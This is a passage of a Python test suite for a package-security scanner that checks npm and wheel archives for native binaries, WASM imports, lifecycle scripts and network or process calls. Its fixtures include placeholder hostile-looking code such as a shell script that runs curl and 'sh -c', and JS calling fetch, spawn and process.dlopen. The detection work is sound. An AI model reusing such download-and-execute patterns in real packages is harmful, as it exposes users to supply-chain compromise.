    def test_native_imports_are_scoped_to_the_table(self):
        import struct

        # Inert nlist records, no segments or instructions.
        strings = b"\0_connect\0_posix_spawn\0_PRIVATE\0_dlopen\0"
        symbols = b"".join(
            struct.pack("<IBBHQ", strings.index(name), kind, 0, 0, 0)
            for name, kind in [
                (b"_connect", 1),
                (b"_posix_spawn", 1),
                (b"_PRIVATE", 1),
                (b"_dlopen", 15),
            ]
        )
        head = struct.pack("<8I", 0xFEEDFACF, 0x0100000C, 0, 6, 1, 24, 0, 0)
        cmd = struct.pack("<6I", 2, 24, 56, 4, 56 + len(symbols), len(strings))
        body = head + cmd + symbols + strings
        result = self.member_report("item$PRIVATE.bin", body)
        self.assertEqual(
            {f["rule"] for f in result},
            {"npm.native-payload", "package.uninspected-members"},
        )
        self.assertIn("3 named and 0 ordinal", str(result))
        self.assertIn("network, process launch", str(result))
        self.assertNotIn("runtime linking", str(result))
        self.assertIn(hashlib.sha256(body).hexdigest(), str(result))
        result = self.member_report("file.node", body[:-1])
        self.assertIn("Header targets arm64.", str(result))
        self.assertIn("inventory incomplete", str(result))
        self.assertNotIn("process launch", str(result))

    def test_wasm_memory_exports_and_start_are_distinct(self):
        header = b"\0asm\x01\0\0\0"

        def section(tag, body):
            return bytes([tag, len(body)]) + body

        types = section(1, b"\x01\x60\0\0")
        functions = section(3, b"\x01\0")
        code = section(10, b"\x01\x02\0\x0b")
        defined = section(5, b"\x01\0\x02")
        exports = section(7, b"\x03\x06_start\0\0\x0b_initialize\0\0\x07PRIVATE\x02\0")
        result = self.member_report(
            "test.wasm", header + types + functions + defined + exports + code
        )
        self.assertIn("1 framed function bodies, 2 function exports", str(result))
        self.assertIn(
            "Defined memory starts at 2 pages, maximum unspecified", str(result)
        )
        self.assertIn("Exports memory", str(result))
        self.assertIn("Exports _start.", str(result))
        self.assertIn("Exports _initialize.", str(result))
        self.assertNotIn("Declares a start function", str(result))
        imported = section(2, b"\x01\x07PRIVATE\x01m\x02\x03\x02\x08")
        result = self.member_report(
            "object.dat",
            header + types + imported + functions + section(8, b"\0") + code,
        )
        self.assertIn("Shared memory", str(result))
        self.assertIn("Imported memory starts at 2 pages, maximum 8 pages", str(result))
        self.assertIn("Declares a start function", str(result))
        self.assertNotIn("Exports _start.", str(result))

    def test_wasm_framing_failures_preserve_host_evidence(self):
        header = b"\0asm\x01\0\0\0"

        def section(tag, body):
            return bytes([tag, len(body)]) + body

        imports = section(2, b"\x01\x06wasi:x\x07fd_read\0\0")
        funcs = section(3, b"\x01\0")
        memory = section(5, b"\x01\0\x01")
        for tail in [
            funcs,
            funcs + section(10, b"\0"),
            funcs + section(10, b"\x01\x02\0\0"),
            funcs + section(10, b"\x01\x7f\0\x0b"),
            funcs + section(10, b"\x01\x02\x01\x0b"),
            section(3, b"\xff\xff\xff\xff\x0f"),
            memory + memory,
            memory + funcs,
            section(5, b"\x01\x01\x03\x02"),
            section(5, b"\x01\x02\x01"),
            section(5, b"\x01\0\x81\x80\x04"),
            section(7, b"\x01\x01x\x02\0"),
            section(7, b"\x01\x01x\0\x01"),
            section(7, b"\x02\x01x\0\0\x01x\0\0"),
            section(7, b"\x01\x01\xff\0\0"),
            section(7, b"\x81\x20"),
            section(8, b"\x01"),
            section(16, b""),
        ]:
            with self.subTest(tail=tail):
                result = self.member_report("image.png", header + imports + tail)
                self.assertIn("descriptor I/O", str(result))
                self.assertIn("framing incomplete", str(result))
                self.assertIn("package.uninspected-members", str(result))
                self.assertNotIn("framed function bodies", str(result))

    def test_wasm_host_indicators_and_malformed_sections(self):
        def section(tag, body):
            self.assertLess(len(body), 128)
            return bytes([tag, len(body)]) + body

        def string(body):
            return bytes([len(body)]) + body

        header = b"\0asm\x01\0\0\0"
        entries = [
            (b"wasi_snapshot_preview1", b"path_open"),
            (b"PRIVATE", b"__wbg_require_123456789abcdef0"),
        ]
        payload = bytes([len(entries)]) + b"".join(
            string(m) + string(n) + b"\0\0" for m, n in entries
        )
        imports = section(2, payload)
        start = section(8, b"\x01")
        result = self.member_report("image.png", header + imports + start)
        self.assertIn("module loading", str(result))
        self.assertIn("filesystem", str(result))
        self.assertIn("start function", str(result))
        self.assertIn("package.uninspected-members", str(result))
        for suffix in (
            start + start,
            section(8, b"\0\0"),
            imports[:-1],
            section(2, b"\x01\xff"),
        ):
            result = self.member_report("demo.wasm", header + suffix)
            self.assertIn("unsupported section", str(result))
            self.assertNotIn("module loading", str(result))

    def test_js_with_dollar_sign_keeps_original_checks_and_redaction(self):
        result = self.member_report(
            "entry$PRIVATE.js", b"fetch(example); spawn(example);", 10
        )
        self.assertEqual(
            {f["rule"] for f in result},
            {"npm.unusual-source-name", "source.network-and-process"},
        )
        self.member_report("entry$PRIVATE.js", b"\x7fELF" + bytes(60))
        for name, body in [
            ("entry$PRIVATE.js", b"const x = ;"),
            ("entry$PRIVATE.js", b"#!/bin/sh\n"),
            ("entry$(PRIVATE).js", b""),
            ("dir$PRIVATE/name.js", b""),
            ("x$PRIVATE.json", b"{}"),
        ]:
            self.member_report(name, body)
        self.member_report("entry$PRIVATE.js", b"", executable=True)

    def test_declarative_config_boundaries(self):
        for name, raw in [
            (".taprc", b"timeout: 10\nplugin:\n  - demo\n"),
            (".eslintrc", b'{"rules":{"demo":["error",{var:"never",const:"never"}]}}'),
        ]:
            self.assertIn("npm.tool-configuration", self.member_scan(name, raw, 10))
        for name, raw in [
            (".taprc", b"plugin:\n  - !tag\n"),
            (".taprc", b"timeout: 1\ntimeout: 2"),
            (".taprc", b"files:\n  - ../demo\n"),
            (".taprc", b"plugin:\n"),
            (".eslintrc", b'{root:true,"root":false}'),
            (".eslintrc", rb'{root:true,"\u0072oot":false}'),
            (".eslintrc", b"{root:run()}"),
            (".jshintrc", b'{"strict":true,"strict":true}'),
            (
                "LICENSE",
                b"MIT License\n\nCopyright (c) 2026 Example\n\n" + b"placeholder " * 85,
            ),
        ]:
            with self.subTest(name=name):
                self.member_scan(name, raw, 12, executable=name == "LICENSE")

    def test_embedded_files_keep_evidence_without_echoing_values(self):
        for name, body, rule in [
            ("build.gyp", b"{'actions': ['PRIVATE']}", "npm.gyp-directives"),
            (".env", b"TEST_KEY=PRIVATE", "npm.embedded-environment"),
            (
                ".gitmodules",
                b'[submodule "example"]\n  url = PRIVATE',
                "npm.embedded-submodules",
            ),
            (
                "yarn.lock",
                b'# yarn lockfile v1\n\nsample@1.0.0:\n  version "1.0.0"\n  resolved "https://registry.npmjs.org/sample/-/sample-1.0.0.tgz"\n',
                "npm.embedded-yarn",
            ),
        ]:
            rules = self.member_scan(name, body, 12)
            self.assertTrue({rule, "package.uninspected-members"} <= rules)
        self.assertNotIn(
            "npm.embedded-yarn", self.member_scan("yarn.lock", b"not a lock", 12)
        )

    def test_bounded_plist_inventory(self):
        preamble = b'<?xml version="1.0" encoding="UTF-8"?>'
        start = b'<plist version="1.0"><dict>'
        field = b"<key>com.apple.security.cs.allow-jit</key><true/>"
        end = b"</dict></plist>"
        body = preamble + start + field + end
        self.assertIn(
            "npm.apple-entitlements", self.member_scan("example.plist", body, 10)
        )
        self.assertIn(
            "npm.apple-entitlements",
            self.member_scan("example.plist", body, 12, executable=True),
        )
        for invalid in [
            preamble + b'<!DOCTYPE plist SYSTEM "PRIVATE">' + start + field + end,
            preamble + start + field + field + end,
            body + b"trailing",
            body.replace(b"<true/>", b"<string>value</string>"),
            body.replace(b"allow-jit", b"&PRIVATE;"),
        ]:
            self.member_scan("example.plist", invalid, 12)

    def test_proto_imports_and_unknown_language(self):
        prefix = b'syntax = "proto3"; package demo; '
        valid = (
            prefix
            + b'import "sub/types.proto"; message Demo { string id = 1; } service API { rpc Read(Demo) returns (Demo); }'
        )
        results = self.member_report("schema.proto", valid, 10)
        self.assertIn("npm.protobuf-schema", str(results))
        self.assertIn("1 imports", str(results))
        for raw in [
            b"message MissingPreamble {}",
            valid + b"trailing",
            valid + b"/*",
            valid.replace(b"sub/types", b"../types"),
            prefix + b"message Invalid { string x = ; }",
            prefix + b"message Invalid { call(example); }",
            prefix + b"message Nested {" * 40 + b"}" * 40,
            prefix + b"service Api { rpc X(Invalid) returns (); }",
        ]:
            self.member_scan("schema.proto", raw, 12)
        self.member_scan("schema.proto", valid, 12, executable=True)

    def test_documents_require_complete_structures(self):
        for name, valid, extra in [
            ("notes.jsdoc", b"/** note */\n/** text */", b"demo()"),
            ("tool.1", b'.TH "DEMO" 1\n.SH NAME\ndemo\n', b".so other\n"),
            ("range.bnf", b"expr ::= 'a' | 'b'\n", b"missing ::= ("),
            (
                "ChangeLog",
                b"2026-01-01: v2\n  * fix\n2025-01-01: v1\n  * initial\n",
                b"extra",
            ),
        ]:
            self.member_scan(name, valid, 0)
            self.member_scan(name, valid + extra, 12)
            self.member_scan(name, valid, 12, executable=True)
        self.member_scan("notes.jsdoc", b"/**/demo();/**/", 12)
        self.member_scan("range.bnf", b"expr ::= a\nexpr ::= b", 12)

    def test_icon_reader_rejects_truncation_and_extra_data(self):
        import struct
        import zlib

        def chunk(kind, body):
            return (
                struct.pack(">I", len(body))
                + kind
                + body
                + struct.pack(">I", zlib.crc32(kind + body))
            )

        def png(pixels=b"\0" * 5, extra=b""):
            header = struct.pack(">IIBBBBB", 1, 1, 8, 6, 0, 0, 0)
            return (
                b"\x89PNG\r\n\x1a\n"
                + chunk(b"IHDR", header)
                + chunk(b"IDAT", zlib.compress(pixels) + extra)
                + chunk(b"IEND", b"")
            )

        image = png()
        ico = (
            struct.pack("<HHHBBBBHHII", 0, 1, 1, 1, 1, 0, 0, 1, 32, len(image), 22)
            + image
        )
        self.member_scan("demo.ico", image, 0)
        self.member_scan("demo.ico", ico, 0)
        for bad in [
            image[:-1],
            image + b"tail",
            image[:-1] + b"\xff",
            png(b"\x05" + bytes(4)),
            png(bytes(20)),
            png(extra=b"x"),
            ico[:-1],
            ico + b"tail",
            ico[:18] + b"\xff" * 4 + image,
        ]:
            self.member_scan("demo.ico", bad, 12)
        self.member_scan("demo.ico", image, 12, executable=True)
        many = self.archive(
            [("package/package.json", b"{}")]
            + [(f"package/{n}.ico", image) for n in range(20)]
        )
        self.scan("many.tgz", many, 12, "--integrity", integrity(many))

    def test_compact_js_requires_complete_syntax_and_review(self):
        # The file crosses a parser input boundary. Both sides must be visited.
        text = b"fetch(example);" + (b"placeholder();" * 2600) + b"spawn(example);"
        rules = self.member_scan("module.min.js", text, 10)
        self.assertEqual(rules, {"npm.compact-source", "source.network-and-process"})
        self.scan("standalone.js", text, 12)
        for name, body in [
            ("entry.js", b"const s='" + b";" * 33000 + b"';"),
            ("entry.mjs", b"/*" + b";" * 33000 + b"*/"),
            ("entry.cjs", b"const pattern=/" + b";" * 33000 + b"/;"),
            ("entry.js", text + b"function broken("),
            ("entry.js", text + b"\xff"),
            ("entry.js", text + b"\x00"),
            ("entry.js", b"placeholder();" * 38000),
            ("entry.ts", text),
            ("entry.js", b"x" * 32769),
            ("entry.js", b"x();" * 26000),
        ]:
            with self.subTest(name=name, size=len(body)):
                self.assertNotIn("npm.compact-source", self.member_scan(name, body, 12))
        # One multibyte character straddles the first 32 KiB boundary.
        body = (
            b"x();" * 8191 + b"'ab" + "\u20ac".encode() + b"';process.dlopen(example);"
        )
        self.assertIn("source.native-loader", self.member_scan("utf8.js", body, 10))

    def test_replacement_character_requires_verified_literal(self):
        for body in ["const text='�';", "// �\nlet x=0;"]:
            self.assertIn(
                "npm.compact-source", self.member_scan("lib.js", body.encode(), 10)
            )
        for body in [
            "const x=�;",
            "const x='�'; �",
            "const x=/�/;",
            "const x=\x60�\x60;",
        ]:
            self.member_scan("lib.js", body.encode(), 12)
        self.scan("lib.js", "const text='�';", 12)

    def test_binary_inventory_is_never_approval(self):
        wasm = b"\0asm\x01\0\0\0\x02\x0c\x01\x06wasi:x\x01f\0\0"
        for name, body, rule in [
            ("demo.node", b"\x7fELF" + bytes(64), "npm.native-payload"),
            ("demo", b"\xcf\xfa\xed\xfe" + bytes(32), "npm.native-payload"),
            ("image.png", b"\xca\xfe\xba\xbe" + bytes(8), "npm.native-payload"),
            ("image.jpg", wasm, "npm.wasm-payload"),
            ("body.wasm", wasm[:-1], "npm.wasm-payload"),
            ("other.json", b"\0asm\x02\0\0\0", "npm.wasm-payload"),
        ]:
            with self.subTest(member=name):
                self.assertEqual(
                    self.member_scan(name, body, 12),
                    {rule, "package.uninspected-members"},
                )
        path = self.root / "demo.tgz"
        raw = self.archive(
            [("package/package.json", b"{}"), ("package/code.wasm", wasm)]
        )
        path.write_bytes(raw)
        result = self.cli(12, "--json", "inspect", path, "--integrity", integrity(raw))
        self.assertIn("1 declared imports, 1 from WASI", str(result))
        self.assertIn(hashlib.sha256(wasm).hexdigest(), str(result))
        self.assertNotIn("wasi:x", str(result))
        self.assertEqual(
            self.scan("bad.tgz", raw, 11, "--integrity", integrity(b"other")),
            {"npm.integrity-mismatch"},
        )

    def test_makefile_flow_and_metadata_boundaries(self):
        for name, body, rule in [
            ("Makefile", b"build: input\n\ttool input > output\n", "npm.make-recipe"),
            ("demo.js.flow", b"export type Demo = string;", "npm.flow-source"),
            (".prettierrc", b'{"plugins":["demo"]}', "npm.tool-configuration"),
            (
                ".babelrc",
                b'{\n// comment\n"presets":["demo"],\n}',
                "npm.tool-configuration",
            ),
        ]:
            with self.subTest(name=name):
                self.assertIn(rule, self.member_scan(name, body, 10))
                self.member_scan(name, body, 12, executable=True)
        for name, body in [
            ("Makefile", b"all:\n\t$(DEMO)\n"),
            ("Makefile", b"include demo\nall:\n\ttool\n"),
            ("Makefile", b"all:\n\ttool && other\n"),
            ("demo.js.flow", b"type Broken = ;"),
            ("demo.1", b".Dd Jan 1\n.Dt EXAMPLE 1\n.so other\n"),
            (".eslintrc", b'{\n// comment\r"unknown":true\n}'),
            (".eslintrc", b'{\n// comment\xe2\x80\xa8"unknown":true\n}'),
            (".eslintrc", b'{\n"root":true,\n// comment\n"root":false\n}'),
            (".babelrc", b'{"presets":null}'),
            (".prettierrc", b'{"unknown":"demo"}'),
            (".prototools", b'node = "file:other"'),
            ("CODEOWNERS", b"../dir @team"),
        ]:
            with self.subTest(name=name, body=body):
                self.member_scan(name, body, 12)
        self.member_scan("tool.1", b".Dd Jan 1\n.Dt TOOL 1\n.Sh NAME\ntool\n", 0)
        self.member_scan("CODEOWNERS", b"* @team\n", 0)
        self.member_scan(".prototools", b'node = "20"\n', 0)
        # A shell script still has an uninspected-member finding.
        rules = self.member_scan(
            "run.sh", b"#!/bin/sh\ncurl placeholder\nsh -c placeholder\n", 12
        )
        self.assertTrue(
            {"package.uninspected-members", "source.network-and-shell"} <= rules
        )

    def test_noncanonical_members_and_aliases_never_clear(self):
        root = ("package/package.json", b"{}")
        alias = ("package/./lib/demo.js", b"process.dlopen(example);")
        actual = ("package/lib/demo.js", b"")
        for items in [
            [root, alias],
            [root, alias, actual],
            [root, actual, alias],
            [root, ("package/./../other.js", b"")],
            [root, ("package/./lib/../other.js", b"")],
        ]:
            raw = self.archive(items)
            self.assertIn(
                "package.unsupported-or-limit",
                self.scan("demo.tgz", raw, 12, "--integrity", integrity(raw)),
            )

    def test_types_retry_keeps_runtime_and_comment_boundaries(self):
        for decl in [
            "export default function (x: string): void;",
            "interface Example<in A, out B> { call(a:A): B }",
            "type X=import('demo').Group.Result<number>;",
            "/** example, in prose. */\nexport type * from 'demo';",
            "/** @param {import('demo').T} x */\nexport type * from 'demo';",
        ]:
            with self.subTest(decl=decl):
                self.scan("demo.d.ts", decl, 0)
        self.scan(
            "demo.d.ts", "export type * from 'demo';\nconst x=import('demo').run();", 12
        )
        self.scan(
            "demo.d.ts", "export type * from 'demo';\nlet x = f(1, out value);", 12
        )
        self.assertIn(
            "source.native-loader",
            self.scan(
                "demo.d.ts",
                "export default function (a: number): void;\nprocess.dlopen(x);",
                10,
            ),
        )

    def test_structured_tool_metadata(self):
        root = ("package/package.json", b"{}")
        cases = [
            (".eslintrc", b'{"root":true,"rules":{"demo":["off",],},}', 0),
            (".eslintrc", b'{"extends":"demo",}', 10),
            (".nycrc", b'{"reporter":["demo"]}', 10),
            (".babelrc", b'{"plugins":["demo"]}', 10),
            (".jshintrc", b'{"node":true,"globals":{"demo":false}}', 0),
            (".editorconfig", b"root = true\n[*.js]\nindent_size = 4", 0),
            (".gitattributes", b"* text=auto eol=lf", 0),
            (".npmignore", b"# test files\ntest/*.js\n", 0),
            ("build.tsbuildinfo", b'{"version":"1.2.3","root":[1]}', 0),
            (".gitignore", b"test/*.txt", 0),
            (".nvmrc", b"20.0.1\n", 0),
            (".node-version", b"20", 0),
            ("LICENSE.BSD", b"Copyright\nRedistribution and use", 0),
            (".eslintrc", b'{"root":false,"root":true,}', 12),
            (".eslintrc", b'{"root":true,,}', 12),
            (".eslintrc", b'{"extends":null}', 12),
            (".eslintrc", b'{"root":true} trailing', 12),
            (".nycrc", b'{"require":["demo"]}', 12),
            (".gitattributes", b"* filter=demo", 12),
            (".gitattributes", b"[attr]custom text", 12),
            (".editorconfig", b"root=true\ncommand=demo", 12),
            (".editorconfig", b"[*]\nindent = off", 10),
            (".editorconfig", b"[*]\nindent = off;run", 12),
            (".editorconfig", b"[*]\nindent = off\nrun=true", 12),
            (".nycrc", b'{"instrumentation":"true"}', 12),
            (".nycrc", b'{"instrumentation":false}', 10),
            (".eslintrc", b'{"root":true, // comment\n}', 10),
            (".eslintrc", b'{"root":true, // comment\n"root":false}', 12),
            (".eslintrc", b'{"root":true, // comment\n"run":true}', 12),
            (".eslintrc", b'{"root":true, // comment\r"run":true}', 12),
            (".eslintrc", b'{"root":true, // comment\xe2\x80\xa8"run":true}', 12),
            (".eslintrc", b'{"extends":"a, // b", "run":true}', 12),
            (".babelrc", b'{"plugins":[], // comment\n}', 12),
            (".npmignore", b"#!placeholder\n", 12),
            (".npmignore", b"test\x00", 12),
            (".npmignore", b"../demo", 12),
            (".npmignore", b"\xff", 12),
            (".gitkeep", b"unexpected", 12),
            ("build.tsbuildinfo", b"{}", 12),
            ("build.tsbuildinfo", b'{"version":"1.2.3","root":[],"unknown":0}', 12),
            (".nvmrc", b"20\nextra", 12),
            ("LICENSE.BSD", b"unexpected", 12),
            ("other.conf", b'{"root":true}', 12),
            ("demo.node", b"placeholder", 12),
            ("demo.wasm", b"placeholder", 12),
        ]
        for name, body, code in cases:
            with self.subTest(name=name, body=body):
                raw = self.archive([root, ("package/" + name, body)])
                rules = self.scan("tool.tgz", raw, code, "--integrity", integrity(raw))
                self.assertEqual(
                    rules,
                    {
                        0: set(),
                        10: {"npm.tool-configuration"},
                        12: {"package.uninspected-members"},
                    }[code],
                )
        raw = self.archive([root, ("package/.nycrc", b"{}")], executable=True)
        self.scan("tool.tgz", raw, 12, "--integrity", integrity(raw))

    def test_node_entry_points_still_require_review(self):
        root = ("package/package.json", b"{}")
        for executable in (True, False):
            raw = self.archive(
                [
                    root,
                    ("package/bin/cli", b"#!/usr/bin/env node\nfetch(x); spawn(y);"),
                ],
                executable=executable,
            )
            rules = self.scan("app.tgz", raw, 10, "--integrity", integrity(raw))
            self.assertEqual(rules, {"npm.node-entry", "source.network-and-process"})
        for leaf, body in [
            ("cli", b"#!/usr/bin/env node\nconst x = ;"),
            ("cli", b"#!/usr/bin/env node --extra\n"),
            ("cli", b"#!/usr/bin/env node\n\x00"),
            ("cli", b"#!/bin/sh\n"),
            ("readme.md", b"#!/bin/sh\n"),
        ]:
            raw = self.archive([root, ("package/" + leaf, body)])
            self.scan("app.tgz", raw, 12, "--integrity", integrity(raw))

    def test_legacy_type_package_requires_matching_single_root(self):
        prefix = "demo/"
        root = (prefix + "package.json", b'{"name":"@types/demo","version":"1.0.0"}')
        decl = (
            prefix + "index.d.ts",
            b"export type Result = import('demo').Value<number>;",
        )
        raw = self.archive([decl, root])
        self.scan("types.tgz", raw, 0, "--integrity", integrity(raw))
        self.scan("types.tgz", raw, 11, "--integrity", integrity(b"other"))
        review = self.archive(
            [
                decl,
                (
                    root[0],
                    b'{"name":"@types/demo","version":"1.0.0","scripts":{"install":"echo placeholder"}}',
                ),
            ]
        )
        self.assertIn(
            "npm.lifecycle",
            self.scan("types.tgz", review, 10, "--integrity", integrity(review)),
        )
        for items in [
            [decl],
            [root, ("other/index.d.ts", b"")],
            [decl, ("package/package.json", b"{}")],
            [decl, (root[0], b'{"name":"@types/other","version":"1.0.0"}')],
            [decl, (root[0], b'{"name":"@types/demo"}')],
            [root, ("demo/index.js", b"")],
            [root, ("demo/../outside.d.ts", b"")],
            [root, ("demo/a.d.ts", None)],
            [root, ("demo/index.d.ts", b"type Invalid = ;")],
            [root, decl, ("demo/INDEX.d.ts", b"")],
        ]:
            raw = self.archive(items)
            self.scan("types.tgz", raw, 12, "--integrity", integrity(raw))
        raw = self.archive([decl, root], executable=True)
        self.scan("types.tgz", raw, 12, "--integrity", integrity(raw))

    def test_declaration_retry_validates_roles_and_keeps_findings(self):
        for name in ["example.d.ts", "example.d.mts", "example.d.cts"]:
            self.scan(
                name,
                "export type * from 'demo';\nexport type T = import('demo').Result<number>;",
                0,
            )
        self.scan("example.ts", "export type * from 'demo';", 12)
        for text in [
            "export type * from 'demo';\ntype Broken = ;",
            "export type * from 'demo';\nconst a = import('other').run();",
            "export type * from 'demo';\n// import('other').T",
            "export type * from name;",
            "export type T = import(fn()).Result<number>;",
            "export type * from 'demo';\n" * 513,
        ]:
            self.scan("example.d.ts", text, 12)
        self.assertIn(
            "source.native-loader",
            self.scan(
                "example.d.ts",
                "export type * from 'demo';\nprocess.dlopen(example);",
                10,
            ),
        )

    def test_review_only_wheel_layouts(self):
        for name, member, concern in [
            ("demo.lib", "demo.py", "dotted-distribution"),
            ("demo", "demo/{{folder}}/template.py", "literal-template-directory"),
        ]:
            wheel = make(
                self.root, name, [], contents={member: b"ctypes.CDLL(placeholder)"}
            )
            evidence(self.cache, "advisories:" + name.replace(".", "-") + "==1.0", {})
            out = self.cli(12, "--json", "inspect", wheel, "--cache", self.cache)
            self.assertIn(concern, out["wheels"][0]["concerns"])
            self.assertEqual(
                {f["rule"] for f in out["findings"]},
                {"source.native-loader", "layout.unsupported"},
            )
        for n, member in enumerate(
            [
                "demo/{{../x}}/a.py",
                "demo/{{a b}}/a.py",
                "demo/{{name}}",
                "demo/{{x}}/../a.py",
            ]
        ):
            bad = make(self.root, f"bad{n}", [member])
            self.assertFalse(self.cli(12, "--json", "inspect", bad)["wheels"])
        changed = make(
            self.root,
            "tampered",
            [],
            contents={"demo/{{name}}/source.py": b"ctypes.CDLL(x)"},
            corrupt=True,
        )
        self.assertNotIn(
            "source.native-loader", str(self.cli(12, "--json", "inspect", changed))
        )

    def test_complete_sources_in_bounded_prefix_retain_indicators(self):
        root = ("package/package.json", b'{"scripts":{"prepare":"echo placeholder"}}')
        huge = bytes(17 * 1024 * 1024)
        raw = self.archive(
            [
                root,
                ("package/first.js", b"process.dlopen(example)"),
                ("package/partial.js", b"fetch(example);spawn(example);" + huge),
                ("package/after.js", b"WebAssembly.instantiate(example)"),
            ]
        )
        self.assertEqual(
            self.scan("partial.tgz", raw, 12, "--integrity", integrity(raw)),
            {"npm.lifecycle", "source.native-loader", "package.unsupported-or-limit"},
        )
        self.assertEqual(
            self.scan("partial.tgz", raw, 11, "--integrity", integrity(b"other")),
            {"npm.integrity-mismatch"},
        )
        findings = self.member_report("large", huge)
        self.assertTrue(any("16 MiB expansion limit" in f["evidence"] for f in findings))
        findings = self.member_report("link", None)
        self.assertTrue(any("entry type" in f["evidence"] for f in findings))

    def test_compact_js_only_splits_at_real_collection_delimiters(self):
        for data in [
            b"[" + b"'placeholder'," * 3000 + b"process.dlopen(example)]",
            b"{" + b"item: 'test'," * 3000 + b"last: process.dlopen(example)}",
        ]:
            rules = self.member_scan("dense.js", b"const items=" + data, 10)
            self.assertEqual(rules, {"npm.compact-source", "source.native-loader"})
        commas = b"," * 33000
        for data in [
            b"const x=['" + commas + b"']",
            b"const x=[/*" + commas + b"*/]",
            b"const x=[/" + commas + b"/]",
            b"const x=[" + b"item," * 7000 + b"(",
            b"fn(" + b"item," * 7000 + b"item)",
        ]:
            self.assertNotIn("npm.compact-source", self.member_scan("dense.js", data, 12))

    def test_versioned_type_root_binds_name_version_and_members(self):
        prefix = "demo v1.2/"
        doc = b'{"name":"@types/demo","version":"1.2.34"}'
        root = (prefix + "package.json", doc)
        decl = (prefix + "a.d.ts", b"process.dlopen(example);")
        raw = self.archive([decl, root])
        self.assertEqual(
            self.scan("types.tgz", raw, 10, "--integrity", integrity(raw)),
            {"source.native-loader", "npm.versioned-type-root"},
        )
        for items in [
            [decl, (root[0], doc.replace(b"demo", b"other"))],
            [decl, (root[0], doc.replace(b"1.2.", b"1.20."))],
            [decl, (root[0], doc.replace(b"34", b"34-beta"))],
            [decl, ("demo v1.3/package.json", doc)],
            [("demo v01.2/package.json", doc)],
            [("demo v1/package.json", doc)],
            [decl, root, (prefix + "other.js", b"")],
            [root, (prefix + "link.d.ts", None)],
            [root, (prefix + "../other.d.ts", b"")],
            [decl, root, (prefix + "A.d.ts", b"")],
        ]:
            raw = self.archive(items)
            self.scan("types.tgz", raw, 12, "--integrity", integrity(raw))
        raw = self.archive([decl, root], executable=True)
        self.scan("types.tgz", raw, 12, "--integrity", integrity(raw))

    def test_flat_type_unions_still_charge_nodes_and_nesting(self):
        flat = "type T=" + "|".join(["'a'"] * 200) + ";"
        for name in ["example.d.ts", "example.d.cts", "example.d.mts", "example.ts"]:
            rules = self.scan(name, flat + "\nprocess.dlopen(example);", 10)
            self.assertEqual(rules, {"source.declaration-review", "source.native-loader"})
        for text in [
            flat + "\ntype Broken = ;",
            "type T=" + "A|" * 600 + "B;",
            "type T=" + "A|" * 200 + "(" * 140 + "B" + ")" * 140 + ";",
            "type T=" + "Box<" * 140 + "B" + ">" * 140 + ";",
            "const x=" + "a|" * 200 + "b;",
            flat + "\n" + "f();\n" * 21000,
        ]:
            self.assertIn("source.syntax-or-limit", self.scan("example.d.ts", text, 12))

    def test_additional_declaration_roles_require_complete_tree(self):
        forms = [
            'declare module "demo" {\n    global { interface T {} }\n}',
            "interface T { abstract?: boolean; }",
            "type T = { abstract: string };",
            "type T<P> = { [K in keyof P]? : P[K] };",
        ]
        for form in forms:
            rules = self.scan("fixture.d.ts", form + "\nprocess.dlopen(example);", 10)
            self.assertEqual(rules, {"source.declaration-review", "source.native-loader"})
            self.scan("fixture.d.ts", form + "\ntype Broken = ;", 12)
        for text in [
            "    global { interface T {} }",
            'function f(){\n    global { interface T {} }\n}',
            'const x = " abstract: ";',
            'const x = { abstract: run() };',
            'const x = "]? :";',
        ]:
            self.scan("fixture.d.ts", forms[1] + "\n" + text, 12)
        self.scan("fixture.ts", forms[1], 12)
        self.scan("fixture.d.ts", (forms[1] + "\n") * 513, 12)

    def test_wheel_python_literal_replacement_remains_review_only(self):
        for i, text in enumerate(["x = '�'", '"""Text �"""', "# �"]):
            wheel = make(
                self.root,
                f"plain{i}",
                [],
                contents={"demo.py": (text + "\nctypes.CDLL(example)").encode()},
            )
            result = self.cli(12, "--offline", "--json", "inspect", wheel)
            self.assertEqual(result["assessment"]["local"], "REVIEW")
            self.assertFalse(result["install_authorized"])
            self.assertEqual(
                {f["rule"] for f in result["findings"]},
                {"advisory.missing", "source.literal-replacement", "source.native-loader"},
            )
        for i, raw in enumerate([
            b"x = '\xff'",
            b"x = '\0'",
            "x = �".encode(),
            "x = '�'; y = �".encode(),
            "x = f'�{expr}'".encode(),
            "x = b'�'".encode(),
            "# coding: latin1\nx = '�'".encode(),
            "# �\nx = (".encode(),
        ]):
            wheel = make(self.root, f"invalid{i}", [], contents={"demo.py": raw})
            result = self.cli(12, "--offline", "--json", "inspect", wheel)
            self.assertEqual(result["assessment"]["local"], "UNKNOWN")
        self.scan("standalone.py", "x = '�'", 12)

    def test_partial_archives_keep_evidence_and_unknown(self):
        root = ("package/package.json", b'{"scripts":{"prepare":"echo placeholder"}}')
        cases = [
            (
                [root, ("package/large", bytes(17 * 1024 * 1024))],
                "package.unsupported-or-limit",
            ),
            ([("package/weird!.js", b""), root], "package.uninspected-members"),
            (
                [(f"package/{i}.bin", b"") for i in range(120)] + [root],
                "source.finding-limit",
            ),
            (
                [("package/license", b"#!placeholder"), root],
                "package.uninspected-members",
            ),
            ([("package/NOTICE", b"\x00"), root], "package.uninspected-members"),
        ]
        for items, gap in cases:
            with self.subTest(gap=gap):
                raw = self.archive(items)
                rules = self.scan("partial.tgz", raw, 12, "--integrity", integrity(raw))
                self.assertTrue({"npm.lifecycle", gap} <= rules)
        raw = self.archive([("package/license", b"License text"), root])
        self.assertEqual(
            self.scan("normal.tgz", raw, 10, "--integrity", integrity(raw)),
            {"npm.lifecycle"},
        )
        raw = self.archive([("package/large", bytes(17 * 1024 * 1024)), root])
        self.assertEqual(
            self.scan("limit.tgz", raw, 12, "--integrity", integrity(raw)),
            {"package.unsupported-or-limit"},
        )

    def test_only_ignored_license_allows_header_continuations(self):
        for name, metadata, supported in [
            ("sample", "License: example\n  second line\n  Name: other\n", True),
            ("demo", "License: example\nName: duplicate\n", False),
            ("app", "Requires-Dist: abc\n  more\n", False),
            ("test", "License: example\n  ok\nImport-Name: test\n  other\n", False),
            ("other", "License: example\n  invalid\x00\n", False),
        ]:
            with self.subTest(name=name):
                wheel = make(self.root, name, [name + ".py"], metadata=metadata)
                report = self.cli(12, "--offline", "--json", "inspect", wheel)
                self.assertEqual(bool(report["wheels"]), supported)
                self.assertEqual(
                    "wheel.invalid-or-unsupported"
                    in {r["rule"] for r in report["findings"]},
                    not supported,
                )

    def test_data_destinations_keep_verified_indicators_and_unknown(self):
        for name in ("data", "scripts"):
            wheel = make(
                self.root,
                name,
